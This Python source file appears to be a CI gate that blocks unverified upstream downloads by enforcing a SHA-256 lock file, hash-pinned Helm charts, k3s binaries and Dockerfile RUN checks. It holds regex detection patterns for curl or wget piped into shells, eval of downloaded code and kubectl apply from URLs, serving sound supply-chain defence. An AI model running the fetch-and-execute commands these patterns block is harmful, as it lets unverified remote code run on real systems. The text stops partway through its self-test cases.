#!/usr/bin/env python3
"""#103: 업스트림 아티팩트 검증 우회를 오프라인에서 차단한다 (stdlib 전용, 네트워크 없음).

1) configs/upstream-artifacts.sha256 형식(64 hex + https URL, 중복 금지)
2) scripts/와 csp/ 아래 셸(백슬래시 이어쓰기를 합친 논리 줄)이 원격 내용을 검증 없이 실행/적용하거나
   (remote-exec) 파일·압축 해제로 내려받지(file-download) 않음 — fetch_verified를 거친다(D-UPS-4/5)
3) fetch_verified URL과 k3s 설치 스크립트·k3s 바이너리·Helm tarball URL이 모두 잠금 파일에 존재(D-UPS-6/7)
4) Dockerfile: RUN의 각 명령 조각마다 Python 패키지 설치는 --require-hashes, 원격 실행/다운로드 금지,
   ADD URL은 --checksum=sha256 필수(D-UPS-4/5)
5) k3s는 잠금 파일로 검증한 바이너리로만 설치: 채널 설치(INSTALL_K3S_CHANNEL, `export` 형태 포함)와 같은 줄에
   INSTALL_K3S_SKIP_DOWNLOAD=true|binary가 없는 설치 스크립트 실행(sh/bash/env/sudo/절대 경로/직접 실행,
   INSTALL_K3S_* 변수 없이 K3S_URL·K3S_TOKEN만 준 실행 포함)을 거부하며 예외는 없다(D-UPS-7, D16 대체)
6) VERSIONS.md의 Helm CLI·k3s 설치 스크립트·k3s 바이너리·Ubuntu Box(Vagrant 박스 .box, D-UPS-13) 행이 잠금 파일의 버전과, Kubernetes 행이
   `vX.Y.Z (k3s <태그>)`로, 02-k8s-init.sh의 K3S_VERSION이 그 k3s 릴리스와 일치(D-UPS-6/7)
7) scripts/common/verified-fetch.sh의 fail-closed 동작을 file:// URL로 실측(음성 fixture)
4a) D-UPS-14: Dockerfile RUN이 curl/wget을 쓰면 dockerfile_verified_downloads.py의 엄격한 구조 검사를 통과해야 한다
   (set -e, 다운로드마다 정확히 하나의 SHA-256 줄, 같은 RUN 안에서 다운로드 뒤 `printf ... | sha256sum -c -`, 무력화
   금지, repo1.maven.org https URL과 basename 일치). 그런 파일은 단일 스테이지(digest 고정 FROM)에 ARG(허용 이름)·LABEL·
   USER·검증 다운로드 RUN만 둘 수 있고 heredoc·파서 지시어는 금지(허용 목록). 이 경로는 예전의 느슨한 inline_verified
   판정을 Dockerfile에서 대체한다(셸 스크립트에서는 그대로). Dockerfile은 엄격한 UTF-8로 읽고 줄을 \n으로만 나누며(CRLF·BOM
   허용) 탭 외 제어 문자·그 밖의 Go 공백 문자·앞이 아닌 U+FEFF를 거부하고(다운로드 RUN이 있으면 ASCII만), escape·check 지시어와 docker/dockerfile:1 외 syntax 지시어, 비 ASCII 키워드를 거부하며, 그 규칙 아래에서 BuildKit처럼 이어 붙인다(이어쓰기
   안의 빈 줄·주석 줄은 건너뜀). 검사 대상: Dockerfile*, dockerfile(.*), *.Dockerfile, *.dockerfile, Containerfile*,
   containerfile(.*)(.dockerignore 제외).
8) Helm charts in scripts/ and csp/ must be fetched by fetch_verified and installed from a local archive (D-UPS-9).
   Shell-token parsing recognizes global Helm flags and rejects repository adds, pulls/fetches, --repo and remote
   chart references; only versioned FETCH_DIR archives and explicit relative local paths pass.

D1/D-UPS-5: 남은 검증 공백은 EXCEPTIONS에 (규칙 id, 경로, 줄 조각)과 owner·reason·issue로만 허용하며,
예외를 받는 규칙은 EXCEPTABLE뿐이다(현재 없음: D-UPS-7로 마지막 예외인 k3s 채널이 사라졌다). 다른 규칙에
대한 예외, 빈 필드, 더 이상 어떤
줄과도 맞지 않는(stale) 예외는 실패한다. 이 게이트는 줄 단위 휴리스틱이다: 변수에 담긴 URL로 셸을 실행하는
경우(예: `bash "$INSTALLER"`, k3s 설치 스크립트 변수 K3S_INSTALLER는 예외적으로 잡는다)나 Python urllib 같은 언어 내부 다운로드는 잡지 못한다.
"""
import re
import shlex
import subprocess
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import dockerfile_verified_downloads as verified_downloads  # noqa: E402  (D-UPS-14 shared parser)

REPO_ROOT = Path(__file__).resolve().parents[2]
LOCK = REPO_ROOT / "configs" / "upstream-artifacts.sha256"
HELPER = REPO_ROOT / "scripts" / "common" / "verified-fetch.sh"
SHA = re.compile(r"[0-9a-f]{64}")
URL = re.compile(r"https://[^\s\"']+")
# 가변 참조(브랜치/별칭)로 읽는 URL은 해시가 맞아도 재현 불가하므로 태그/커밋만 허용한다.
MUTABLE_REF = re.compile(r"/(?:main|master|HEAD|latest|stable|release-[^/]*)/|/releases/latest/")
DL = r"(?:curl|wget)"
SHELL = r"(?:(?:ba|z|da|k|c)?sh)"
BINPATH = r"(?:/[\w.-]+)*/?"  # optional absolute path: /bin/bash, /usr/bin/env
SUDO = r"(?:sudo\b(?:\s+(?:--\S+|-[A-Za-z]+(?:\s+(?!-)[^\s|]+)?))*\s+)?"  # sudo [-E] [-u root] ...
ENV = rf"(?:{BINPATH}env\b(?:\s+-\S+)*\s+)?"
# Remote URL that is not loopback (localhost/127.x/[::1] only when followed by a port, path or the end).
REMOTE_URL = r"https?://(?!(?:localhost|127(?:\.\d{1,3}){3}|\[::1\])(?=[:/\s\"']|$))"
REDIRECT = r"\s1?>{1,2}\s*(?!/dev/null\b|&)\S"
K3S_SKIP = r"\bINSTALL_K3S_SKIP_DOWNLOAD=[\"']?(?:true|binary)[\"']?(?=\s|;|$)"
# D-UPS-5: every rule has an id. Only rules in EXCEPTABLE accept an exception, so a documented
# exception for one rule can never satisfy another. D-UPS-7 removed the last exception (the k3s
# channel); the mechanism stays for a future, reviewed gap.
RULES = {
    # remote content executed or applied without fetch_verified
    "remote-exec": [
        # downloader piped (through any filters) into a shell, optionally via sudo/env/VAR=value
        re.compile(rf"\b{DL}\b[^\n]*\|\s*{SUDO}{ENV}(?:\w+=\S*\s+)*{BINPATH}{SHELL}\b"),
        # ... or into an interpreter reading its program from stdin (not `-c`/`-m`, which parse data)
        re.compile(rf"\b{DL}\b[^\n]*\|\s*{SUDO}{ENV}(?:\w+=\S*\s+)*{BINPATH}(?:python[0-9.]*|perl|ruby|node)\b(?!\s+-[cm]\b)"),
        re.compile(rf"\b{DL}\b[^\n]*\|\s*{SUDO}{BINPATH}kubectl\b"),
        # process substitution, or command substitution executed by a shell/eval/source
        re.compile(rf"<\(\s*{SUDO}{DL}\b"),
        re.compile(rf"\b(?:{SHELL}\s+-c|eval|source)\b[^\n]*(?:\$\(|`)\s*{SUDO}{DL}\b"),
        # kubectl apply/create/replace from a URL: -f URL, -f=URL, --filename URL, --filename=URL
        re.compile(r"\bkubectl\b[^\n]*\s(?:-f|--filename)(?:=|\s+)[\"']?https?://"),
    ],
    # downloaded bytes written somewhere (file, unpacker) without fetch_verified. Needs a literal remote
    # URL: a variable URL or loopback test traffic (127.0.0.1/localhost) is a documented limit, not a hit.
    "file-download": [
        re.compile(rf"\bcurl\b(?=[^\n]*{REMOTE_URL})[^\n|]*(?:\s-o\s*(?!/dev/null\b)[^\s-]|\s-[A-Za-z]*o(?:\s+|(?=[/.~$\"']))(?!/dev/null\b)\S"
                   r"|\s-[A-Za-z]*O\b|\s--remote-name(?:-all)?\b|\s--output-dir\b"
                   rf"|\s--output(?:=|\s+)(?!/dev/null\b)\S|{REDIRECT})"),
        re.compile(rf"\bwget\b(?=[^\n]*{REMOTE_URL})[^\n|]*{REDIRECT}"),
        re.compile(rf"\b{DL}\b(?=[^\n]*{REMOTE_URL})[^\n]*\|[^\n]*{REDIRECT}"),
        re.compile(rf"\bwget\b(?=[^\n]*{REMOTE_URL})(?![^\n]*(?:--spider\b|\s-[A-Za-z]*O\s*-(?=\s|$)|\s-O\s*/dev/null\b"
                   r"|--output-document(?:=|\s+)(?:-|/dev/null)\b))"),
        re.compile(rf"\b{DL}\b(?=[^\n]*{REMOTE_URL})[^\n]*\|\s*{SUDO}{BINPATH}(?:tar|unzip|gunzip|bunzip2|xz|zcat|install|tee|dd|cpio)\b"),
    ],
    # D-UPS-7: the k3s binary must be the lock-verified one. A channel install, or any run of the
    # installer without INSTALL_K3S_SKIP_DOWNLOAD=true|binary on the same line (otherwise the installer
    # downloads and self-checks the binary), is rejected; there is no exception. "binary" is accepted
    # because the pinned v1.36.7+k3s1 install.sh (byte-identical to v1.36.6+k3s1's) skips the binary download for it
    # (can_skip_download_binary). An installer run is: any shell (sh/bash/..., also via sudo, env or
    # an absolute path) given the installer file (K3S_INSTALLER or a k3s install script path), the
    # installer file executed directly, or any shell script run on a line that names an INSTALL_K3S_*
    # variable (assignment or `export NAME`).
    "k3s-binary": [
        re.compile(r"\bINSTALL_K3S_CHANNEL\b"),
        re.compile(rf"^(?!.*{K3S_SKIP})(?=.*(?:^|[\s;&|(/]){SHELL}\s+(?:-\w+\s+)*[\"']?[^\s\"';]*"
                   r"(?:K3S_INSTALLER|k3s[^\s\"';]*install|install[^\s\"';]*k3s))"),
        re.compile(rf"^(?!.*{K3S_SKIP})(?:.*[;&|]\s*)?(?:\w+=\S*\s+)*{SUDO}(?:env\s+(?:\w+=\S*\s+)*)?"
                   r"[\"']?\$\{?K3S_INSTALLER\b"),
        re.compile(rf"^(?!.*{K3S_SKIP})(?=.*\bINSTALL_K3S_\w+\b)(?=.*(?:^|[\s;&|(/]){SHELL}\s+\S)"),
    ],
}
EXCEPTABLE: set[str] = set()
# The verified download implementation itself is the one place allowed to write curl output to a file.
IMPLEMENTATION_FILES = {"scripts/common/verified-fetch.sh"}
# (rule id, repo-relative path, line fragment) -> owner, reason, issue.
EXCEPTIONS: dict = {}
# Installer URLs that must be lock-pinned wherever they appear (download or probe), so the bootstrap
# and the Kakao egress probe cannot drift apart (D-UPS-6).
PINNED_URL = re.compile(r"https://(?:raw\.githubusercontent\.com/k3s-io/k3s/[^\s\"']+/install\.sh"
                        r"|github\.com/k3s-io/k3s/releases/download/[^\s\"']+"
                        r"|get\.helm\.sh/helm-[^\s\"']+\.tar\.gz)")
VERSIONS = REPO_ROOT / "VERSIONS.md"
VERSION_ROWS = {
    "Helm CLI (bootstrap)": re.compile(r"https://get\.helm\.sh/helm-(v[0-9][^-/]*)-linux-[a-z0-9]+\.tar\.gz"),
    "k3s installer script": re.compile(r"https://raw\.githubusercontent\.com/k3s-io/k3s/([^/]+)/install\.sh"),
    "k3s binary": re.compile(r"https://github\.com/k3s-io/k3s/releases/download/([^/]+)/k3s(?:-arm64)?"),
    "Cilium": re.compile(r"https://helm\.cilium\.io/cilium-([0-9]+\.[0-9]+\.[0-9]+)\.tgz"),
    "MetalLB": re.compile(r"https://github\.com/metallb/metallb/releases/download/metallb-chart-([0-9]+\.[0-9]+\.[0-9]+)/metallb-[0-9]+\.[0-9]+\.[0-9]+\.tgz"),
    "Flink K8s Operator": re.compile(r"https://archive\.apache\.org/dist/flink/flink-kubernetes-operator-([0-9]+\.[0-9]+\.[0-9]+)/flink-kubernetes-operator-[0-9]+\.[0-9]+\.[0-9]+-helm\.tgz"),
    # D-UPS-13: the Vagrant box's per-provider .box files (cluster.env/Vagrantfile side: scripts/cluster/vagrant-box-pin.py).
    "Ubuntu Box": re.compile(r"https://github\.com/dasomel/kube-ready-box/releases/download/v([0-9]+\.[0-9]+\.[0-9]+)/[a-z0-9_.-]+-\1\.box"),
}
K3S_INIT = REPO_ROOT / "scripts" / "cluster" / "02-k8s-init.sh"
K3S_VERSION_LINE = re.compile(r'^K3S_VERSION="([^"]+)"$', re.M)
DOCKER_ADD_URL = re.compile(r"^\s*ADD\b(?![^\n]*--checksum=sha256:[0-9a-f]{64})[^\n]*\bhttps?://", re.I)
PIP_INSTALL = re.compile(r"\b(?:pip[0-9.]*|python[0-9.]*\s+-m\s+pip|uv\s+pip)\s+install\b")


def load_lock(path: Path) -> dict[str, str]:
    entries: dict[str, str] = {}
    for number, line in enumerate(path.read_text(encoding="utf-8").splitlines(), 1):
        if not line.strip() or line.startswith("#"):
            continue
        parts = line.split()
        if len(parts) != 2 or not SHA.fullmatch(parts[0]) or not parts[1].startswith("https://"):
            raise ValueError(f"{path}:{number}: expected '<64 hex sha256>  https://<url>'")
        if MUTABLE_REF.search(parts[1]):
            raise ValueError(f"{path}:{number}: mutable ref (branch/latest) in pinned URL: {parts[1]}")
        if parts[1] in entries:
            raise ValueError(f"{path}:{number}: duplicate entry for {parts[1]}")
        entries[parts[1]] = parts[0]
    if not entries:
        raise ValueError(f"{path}: empty lock file")
    return entries


def logical_lines(text: str):
    """Join backslash continuations; drop whole-line comments. Yields (first line number, code)."""
    buffer, start = [], 0
    for number, line in enumerate(text.splitlines(), 1):
        if line.lstrip().startswith("#"):
            continue
        if not buffer:
            start = number
        if line.rstrip().endswith("\\"):
            buffer.append(line.rstrip()[:-1])
            continue
        buffer.append(line)
        yield start, " ".join(part.strip() for part in buffer)
        buffer = []
    if buffer:
        yield start, " ".join(part.strip() for part in buffer)


CHECKSUM_RUN = re.compile(r"\bsha(?:256|512)sum\s+(?:-c|--check)\b|\bshasum\s+-a\s+(?:256|512)\s+(?:-c|--check)\b")
OUTPUT_TARGET = re.compile(r"\s(?:-o|--output)(?:=|\s*)[\"']?([^\s\"';]+)")
HASHED_TARGET = re.compile(r"\b(?:[0-9a-f]{64}|[0-9a-f]{128})\s+[\"']?([^\s\"';]+)")


def inline_verified(code: str) -> bool:
    """A download is verified in place when every file it writes is checked against a literal hash in
    the same command with sha256sum/sha512sum -c (the Flink image pattern)."""
    if not CHECKSUM_RUN.search(code):
        return False
    targets = set(OUTPUT_TARGET.findall(code)) - {"/dev/null"}
    return bool(targets) and targets <= set(HASHED_TARGET.findall(code))


HELM_VALUE_FLAGS = {"-f", "--values", "--set", "--set-string", "--set-file", "--set-json", "--namespace", "-n",
                    "--version", "--timeout", "--kubeconfig", "--repository-config", "--repository-cache",
                    "--kube-context", "--username", "--password", "--cert-file", "--key-file", "--ca-file",
                    "--output-dir", "--keyring", "--registry-config", "--history-max", "--description"}
HELM_GLOBAL_VALUE_FLAGS = {"--namespace", "-n", "--kubeconfig", "--kube-context", "--repository-config",
                           "--repository-cache", "--registry-config", "--burst-limit", "--qps"}
VERIFIED_HELM_ARCHIVE = re.compile(r"\$\{FETCH_DIR\}/[A-Za-z0-9][A-Za-z0-9._-]*-\d+\.\d+\.\d+(?:-helm)?\.tgz")
HELM_REMOTE_SCHEME = re.compile(r"^(?:https?://|oci://)", re.I)
HELM_REPO_CHART = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]*/[A-Za-z0-9][A-Za-z0-9._-]*$")


def helm_chart_errors(code: str) -> list[str]:
    """Inspect tokenized Helm invocations and reject every remote chart acquisition path (D-UPS-9)."""
    errors = []
    try:
        tokens = shlex.split(code, comments=True)
    except ValueError:
        return ["unparsable helm command — cannot verify chart is a locked local archive"] if re.search(r"\bhelm\b", code) else []
    i = 0
    while i < len(tokens):
        if tokens[i] != "helm":
            i += 1
            continue
        i += 1
        while i < len(tokens) and tokens[i].startswith("-"):
            flag = tokens[i]
            if flag in HELM_GLOBAL_VALUE_FLAGS and i + 1 < len(tokens):
                i += 2
            else:
                i += 1
        if i >= len(tokens):
            continue
        command = tokens[i]
        i += 1
        if command == "repo":
            if i < len(tokens) and tokens[i] == "add":
                errors.append("helm repo add is forbidden; fetch and verify chart archives")
            continue
        if command not in {"install", "upgrade", "template", "pull", "fetch"}:
            continue
        args = tokens[i:]
        if command in {"pull", "fetch"}:
            errors.append(f"helm {command} is forbidden; fetch charts with fetch_verified")
            continue
        if any(arg == "--repo" or arg.startswith("--repo=") for arg in args):
            errors.append("Helm --repo is forbidden; use a locked local chart archive")
        positionals, j = [], 0
        while j < len(args):
            arg = args[j]
            if arg == "--":
                positionals.extend(args[j + 1:])
                break
            if arg.startswith("-"):
                if "=" not in arg and arg in HELM_VALUE_FLAGS:
                    j += 2
                else:
                    j += 1
                continue
            positionals.append(arg)
            j += 1
        chart_index = 1 if command in {"install", "upgrade", "template"} and positionals else -1
        if chart_index < 0 or len(positionals) <= chart_index:
            continue
        chart = positionals[chart_index]
        if VERIFIED_HELM_ARCHIVE.fullmatch(chart):
            continue
        if chart.startswith(("./", "../")):
            continue
        if chart.startswith(("${BELUGA_ROOT}/", "$BELUGA_ROOT/")):
            continue
        if HELM_REMOTE_SCHEME.match(chart) or HELM_REPO_CHART.fullmatch(chart):
            errors.append(f"remote Helm chart reference is forbidden: {chart}")
        else:
            errors.append(f"Helm chart must be a verified FETCH_DIR archive or relative local path: {chart}")
    return errors


# D-UPS-9 (review of #545): instead of enumerating every way a shell line can reach a remote chart,
# each non-comment logical line in the scanned scripts that mentions the Helm binary (also after
# deleting whitespace, quotes, backslashes and $(){}`, so "h\\<newline>elm" or "he""lm" still count)
# must equal one of these reviewed lines (whitespace collapsed). A changed or new Helm line fails
# until this list is updated in review; an entry no longer present fails as stale. Threat model:
# this stops unreviewed drift to remote charts; it does not defend against deliberately hidden
# indirection (e.g. a binary name built at run time), which the independent review gate covers.
HELM_LINES = (
    ('scripts/cluster/03-cni-metallb.sh',
     'install_helm() {'),
    ('scripts/cluster/03-cni-metallb.sh',
     'x86_64 | amd64) arch="amd64"; url="https://get.helm.sh/helm-v4.3.3-linux-amd64.tar.gz" ;;'),
    ('scripts/cluster/03-cni-metallb.sh',
     'aarch64 | arm64) arch="arm64"; url="https://get.helm.sh/helm-v4.3.3-linux-arm64.tar.gz" ;;'),
    ('scripts/cluster/03-cni-metallb.sh',
     'if ! fetch_verified "${url}" "${tmp}/helm.tar.gz" || ! tar -xzf "${tmp}/helm.tar.gz" -C "${tmp}" "linux-${arch}/helm" || ! install -m 0755 "${tmp}/linux-${arch}/helm" /usr/local/bin/helm; then'),
    ('scripts/cluster/03-cni-metallb.sh',
     'if ! command -v helm &>/dev/null; then'),
    ('scripts/cluster/03-cni-metallb.sh',
     'install_helm || { log_error "Helm install failed (verified download)."; exit 1; }'),
    ('scripts/cluster/03-cni-metallb.sh',
     'fetch_verified https://helm.cilium.io/cilium-1.20.5.tgz "${FETCH_DIR}/cilium-1.20.5.tgz"'),
    ('scripts/cluster/03-cni-metallb.sh',
     'helm upgrade --install cilium "${FETCH_DIR}/cilium-1.20.5.tgz" --namespace kube-system --version 1.20.5 --set ipam.mode=kubernetes --set kubeProxyReplacement=true --set k8sServiceHost="${MASTER_IP}" --set k8sServicePort=6443'),
    ('scripts/cluster/03-cni-metallb.sh',
     'helm upgrade --install metallb "${FETCH_DIR}/metallb-0.16.2.tgz" --namespace metallb-system --create-namespace --version 0.16.2'),
    ('scripts/gitops/01-argocd-bootstrap.sh',
     'helm template "${chart}" "${BELUGA_ROOT}/gitops/charts/${chart}" --show-only templates/00-ephemeral-limitranges.yaml | kubectl apply -f - || log_warn "LimitRange pre-apply failed for ${chart}; operator pods get defaults on their next restart"'),
    ('scripts/gitops/01-argocd-bootstrap.sh',
     'log_info "Installing Flink Kubernetes Operator (helm, 1.15.0)..."'),
    ('scripts/gitops/01-argocd-bootstrap.sh',
     'fetch_verified https://archive.apache.org/dist/flink/flink-kubernetes-operator-1.15.0/flink-kubernetes-operator-1.15.0-helm.tgz "${FETCH_DIR}/flink-kubernetes-operator-1.15.0-helm.tgz"'),
    ('scripts/gitops/01-argocd-bootstrap.sh',
     'helm upgrade --install flink-kubernetes-operator "${FETCH_DIR}/flink-kubernetes-operator-1.15.0-helm.tgz" --version 1.15.0 --namespace streaming --set webhook.create=false'),
    ('scripts/gitops/01-argocd-bootstrap.sh',
     'helm template beluga-platform "${BELUGA_ROOT}/gitops/charts/beluga-platform" "${PLATFORM_EXTRA_VALUES[@]}" --namespace platform-system | kubectl apply -f - || true'),
    ('scripts/gitops/01-argocd-bootstrap.sh',
     'helm template beluga-data "${BELUGA_ROOT}/gitops/charts/beluga-data" --set baseDomain="${BASE_DOMAIN:-local.beluga.internal}" --namespace storage "${DATA_PROFILE_VALUES[@]}" | kubectl apply -f - || true'),
    # D-NP-RESTART-1 (#737): render-only check of the same local chart and values array as the apply above, one
    # template, to a FETCH_DIR file (nothing applied); decides whether a namespace's default-deny-all is expected.
    ('scripts/gitops/01-argocd-bootstrap.sh',
     'helm template beluga-platform "${BELUGA_ROOT}/gitops/charts/beluga-platform" "${PLATFORM_EXTRA_VALUES[@]}" --namespace platform-system --show-only="templates/$1" > "${FETCH_DIR}/deny-$1" || rc=$?'),
)


def helm_mention(code: str) -> bool:
    return "helm" in re.sub(r"[\s'\"\\`$(){}]", "", code)


def helm_line_errors(rel: str, text: str, allowed, used: set) -> list[str]:
    errors = []
    for number, code in logical_lines(text):
        if not helm_mention(code):
            continue
        key = (rel, " ".join(code.split()))
        if key in allowed:
            used.add(key)
        else:
            errors.append(f"{rel}:{number}: [helm-line] Helm line not in the reviewed HELM_LINES allowlist: {key[1]}")
    return errors


def stale_helm_lines(allowed, used: set) -> list[str]:
    return [f"HELM_LINES entry is stale (line changed or removed): {rel}: {line}"
            for rel, line in allowed if (rel, line) not in used]


def excepted(rule: str, rel: str, code: str, exceptions, used: set, exceptable=None) -> bool:
    if rule not in (EXCEPTABLE if exceptable is None else exceptable):
        return False
    for key in exceptions:
        if key[0] == rule and key[1] == rel and key[2] in code:
            used.add(key)
            return True
    return False


def scan_script(rel: str, text: str, lock: dict[str, str], exceptions=None, used=None, exceptable=None) -> list[str]:
    exceptions = EXCEPTIONS if exceptions is None else exceptions
    used = set() if used is None else used
    errors = []
    for number, code in logical_lines(text):
        for url in PINNED_URL.findall(code):
            if url not in lock:
                errors.append(f"{rel}:{number}: installer URL not pinned in lock: {url}")
        if "fetch_verified" in code:
            for url in URL.findall(code):
                if url not in lock:
                    errors.append(f"{rel}:{number}: fetch_verified URL not pinned in lock: {url}")
            continue
        for rule, patterns in RULES.items():
            if rule == "file-download" and rel in IMPLEMENTATION_FILES:
                continue
            if rule == "file-download" and inline_verified(code):
                continue
            if any(pattern.search(code) for pattern in patterns) and not excepted(rule, rel, code, exceptions, used,
                                                                                   exceptable):
                errors.append(f"{rel}:{number}: [{rule}] unverified remote artifact (use fetch_verified): {code.strip()}")
        for message in helm_chart_errors(code):
            errors.append(f"{rel}:{number}: [helm-chart] {message}: {code.strip()}")
    return errors


def strip_shell_comment(body: str) -> str:
    return re.sub(r"(^|\s)#.*$", "", body)


def scan_dockerfile(rel: str, text: str) -> list[str]:
    # D-UPS-14: a RUN that downloads is accepted only when the strict structural check passes for it
    # (shared with generate_sbom.py); its findings are reported here, and a RUN that fails it also hits file-download.
    # Same parser as the verified-download check: lines split on \n only, control characters rejected, and under those
    # rules instructions joined as BuildKit joins them (blank and comment lines inside a continuation are skipped).
    report = verified_downloads.check_dockerfile(text)
    errors = [f"{rel}:{finding.line}: [verified-download:{finding.code}] {finding.message}" for finding in report.findings]
    verified_lines = {run.line for run in report.runs if run.ok}
    if not report.runs:  # with a download RUN, check_dockerfile already applied the stricter rules
        errors += [f"{rel}:{finding.line}: [verified-download:{finding.code}] {finding.message}"
                   for finding in verified_downloads.common_findings(text)]
    for number, keyword, args in verified_downloads.instructions(text):
        code = f"{keyword} {args}" if keyword else args
        if DOCKER_ADD_URL.search(code):
            errors.append(f"{rel}:{number}: [docker-add-url] ADD from a URL without --checksum: {code.strip()}")
        if not re.match(r"^\s*RUN\b", code, re.I):
            continue
        body = strip_shell_comment(re.sub(r"^\s*RUN\s+", "", code, flags=re.I))
        for rule in ("remote-exec", "file-download"):
            if rule == "file-download" and number in verified_lines:
                continue
            if any(pattern.search(body) for pattern in RULES[rule]):
                errors.append(f"{rel}:{number}: [{rule}] unverified remote artifact in RUN: {code.strip()}")
        for segment in re.split(r"&&|\|\||;|\|", body):
            if PIP_INSTALL.search(segment) and "--require-hashes" not in segment:
                errors.append(f"{rel}:{number}: [docker-pip] Python package install lacks --require-hashes: "
                              f"{segment.strip()}")
    return errors


def check_exceptions(exceptions, used: set, exceptable=None) -> list[str]:
    exceptable = EXCEPTABLE if exceptable is None else exceptable
    errors = []
    for key, meta in exceptions.items():
        if len(key) != 3:
            errors.append(f"exception {key}: expected (rule, path, fragment)")
            continue
        if key[0] not in exceptable:
            errors.append(f"exception {key}: rule '{key[0]}' does not accept exceptions")
        for field in ("owner", "reason", "issue"):
            if not str((meta or {}).get(field, "")).strip():
                errors.append(f"exception {key}: missing {field}")
        if key not in used:
            errors.append(f"exception {key}: stale (matches no line)")
    return errors


def check_version_rows(lock: dict[str, str], versions_text: str) -> list[str]:
    errors = []
    for component, pattern in VERSION_ROWS.items():
        pinned = {m.group(1) for url in lock for m in [pattern.fullmatch(url)] if m}
        row = next((line for line in versions_text.splitlines() if line.startswith(f"| {component} |")), None)
        if row is None:
            errors.append(f"VERSIONS.md: missing row '{component}'")
            continue
        declared = row.split("|")[2].strip().split()[0]
        if pinned != {declared}:
            errors.append(f"VERSIONS.md: '{component}' is {declared} but the lock pins {sorted(pinned) or 'nothing'}")
    return errors


def check_k3s_version(lock: dict[str, str], init_text: str) -> list[str]:
    """02-k8s-init.sh's K3S_VERSION must name the one k3s release the lock pins (installer and binaries)."""
    tags = {m.group(1) for url in lock for pattern in (VERSION_ROWS["k3s installer script"], VERSION_ROWS["k3s binary"])
            for m in [pattern.fullmatch(url)] if m}
    declared = K3S_VERSION_LINE.findall(init_text)
    if len(declared) != 1:
        return [f"{K3S_INIT.relative_to(REPO_ROOT)}: expected exactly one K3S_VERSION=\"...\" line"]
    if tags != {declared[0]}:
        return [f"{K3S_INIT.relative_to(REPO_ROOT)}: K3S_VERSION {declared[0]} but the lock pins k3s {sorted(tags)}"]
    return []


def check_kubernetes_row(lock: dict[str, str], versions_text: str) -> list[str]:
    """VERSIONS.md's Kubernetes row must read `vX.Y.Z (k3s <tag>)` for the one k3s release the lock pins,
    so a k3s bump cannot leave the Kubernetes version stale (#528 review)."""
    tags = {m.group(1) for url in lock for m in [VERSION_ROWS["k3s binary"].fullmatch(url)] if m}
    row = next((line for line in versions_text.splitlines() if line.startswith("| Kubernetes |")), None)
    if row is None:
        return ["VERSIONS.md: missing row 'Kubernetes'"]
    declared = row.split("|")[2].strip()
    expected = {f"{tag.split('+')[0]} (k3s {tag})" for tag in tags}
    if len(expected) != 1 or declared not in expected:
        return [f"VERSIONS.md: 'Kubernetes' is '{declared}' but the lock pins k3s {sorted(tags)}"]
    return []


SHELL_ROOTS = ("scripts", "csp")
SKIP_PARTS = {"terraform", ".terraform", "node_modules", ".git", ".claude"}
# Fixture text only; assembled so check-dependency-integrity.py does not read it as a real install line.
PIP_CMD = " ".join(("pip", "install"))


# D-UPS-14 self-test fixture: the Flink image's verified-download shape with one jar.
VERIFIED_RUN = ("FROM flink:1@sha256:" + "f" * 64 + "\nRUN set -eu; \\\n"
                "  curl -fsSL -o /opt/flink/lib/a-1.0.jar https://repo1.maven.org/maven2/a/1.0/a-1.0.jar; \\\n"
                "  printf '%s\\n' '" + "a" * 64 + "  /opt/flink/lib/a-1.0.jar' | sha256sum -c -; \\\n"
                "  chmod 0644 /opt/flink/lib/a-1.0.jar\n")


def scan_repo(lock: dict[str, str]) -> list[str]:
    errors, used, helm_used = [], set(), set()
    for root in SHELL_ROOTS:
        for path in sorted((REPO_ROOT / root).rglob("*.sh")):
            rel = path.relative_to(REPO_ROOT)
            if SKIP_PARTS.intersection(rel.parts):
                continue
            text = path.read_text(encoding="utf-8")
            errors += scan_script(str(rel), text, lock, EXCEPTIONS, used)
            errors += helm_line_errors(str(rel), text, set(HELM_LINES), helm_used)
    # D-UPS-14: Dockerfile*, *.Dockerfile, *.dockerfile and Containerfile* (not *.dockerignore).
    dockerfiles = {path for pattern in verified_downloads.DOCKERFILE_GLOBS for path in REPO_ROOT.rglob(pattern)}
    for path in sorted(dockerfiles):
        rel = path.relative_to(REPO_ROOT)
        if SKIP_PARTS.intersection(rel.parts) or not path.is_file() or not verified_downloads.is_dockerfile_name(path.name):
            continue
        try:
            dockerfile_text = verified_downloads.read_dockerfile(path)
        except UnicodeDecodeError as exc:
            errors.append(f"{rel}: [verified-download:character] not valid UTF-8: {exc}")
            continue
        errors += scan_dockerfile(str(rel), dockerfile_text)
    errors += check_exceptions(EXCEPTIONS, used)
    errors += stale_helm_lines(HELM_LINES, helm_used)
    errors += check_version_rows(lock, VERSIONS.read_text(encoding="utf-8"))
    errors += check_k3s_version(lock, K3S_INIT.read_text(encoding="utf-8"))
    errors += check_kubernetes_row(lock, VERSIONS.read_text(encoding="utf-8"))
    return errors


def run_helper(lock_text: str | None, url: str, dest: Path) -> subprocess.CompletedProcess:
    with tempfile.TemporaryDirectory() as tmp:
        lock = Path(tmp) / "lock"
        if lock_text is not None:
            lock.write_text(lock_text, encoding="utf-8")
        return subprocess.run(
            ["bash", "-c", f'source "{HELPER}"; fetch_verified "$1" "$2"', "_", url, str(dest)],
            env={"PATH": "/usr/bin:/bin:/usr/local/bin:/opt/homebrew/bin", "UPSTREAM_LOCK_FILE": str(lock),
                 "VERIFIED_FETCH_PROTO": "=file" if url.startswith("file:") else "=https"},
            capture_output=True, text=True,
        )


def self_test() -> None:
    import hashlib
    with tempfile.TemporaryDirectory() as tmp:
        src = Path(tmp) / "artifact.yaml"
        src.write_bytes(b"kind: Example\n")
        good = hashlib.sha256(src.read_bytes()).hexdigest()
        url = src.as_uri()
        dest = Path(tmp) / "out.yaml"
        # file:// 은 https 계약 밖이라 helper 단위 테스트에서만 쓴다.
        cases = [
            ("valid pin passes", f"{good}  {url}\n", 0, True),
            ("missing lock entry fails closed", f"{good}  file:///other\n", 1, False),
            ("absent lock file fails closed", None, 1, False),
            ("hash mismatch fails closed and removes file", f"{'0' * 64}  {url}\n", 1, False),
            ("malformed hash fails closed", f"abc123  {url}\n", 1, False),
            ("duplicate entries fail closed", f"{good}  {url}\n{good}  {url}\n", 1, False),
            ("extra field fails closed", f"{good}  {url}  extra\n", 1, False),
            ("malformed unrelated line fails closed", f"{good}  {url}\ngarbage\n", 1, False),
        ]
